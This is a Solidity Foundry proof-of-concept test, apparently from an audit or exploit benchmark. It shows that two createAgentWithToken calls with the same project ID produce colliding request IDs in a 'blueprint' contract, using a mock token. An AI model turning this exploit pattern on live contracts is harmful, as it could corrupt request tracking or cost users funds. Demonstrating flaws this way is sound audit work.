// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address user = address(0xB0B);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // Configure payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund and approve user
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("dup-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithToken(pid, prop, address(0), url1, address(mockToken));
        bytes32 req2 = blueprint.createAgentWithToken(pid, prop, address(0), url2, address(mockToken));
        vm.stopPrank();

        // If the vulnerability exists, the second call succeeds and collides on requestID
        assertEq(req1, req2, "requestIDs should collide");
    }
}
